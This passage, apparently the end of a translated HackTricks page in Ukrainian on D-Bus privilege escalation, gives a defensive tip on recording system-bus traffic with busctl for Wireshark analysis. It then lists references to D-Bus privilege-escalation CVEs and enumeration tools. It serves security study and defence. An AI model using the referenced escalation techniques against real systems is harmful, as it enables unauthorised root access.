* Для команди захисту: записуйте трафік системної шини за допомогою `busctl capture > /var/log/dbus_$(date +%F).pcapng` та імпортуйте його до Wireshark для виявлення аномалій.

---

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Підвищення привілеїв через D-Bus у USBCreator в Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: сервіс D-Bus дозволяє будь-якому користувачеві без привілеїв змінювати конфігурацію](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: обхід автентифікації в проксі-сервісі D-Bus Deepin (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus — Вікіпедія](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap — «Nmap для D-Bus»](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org — документація D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
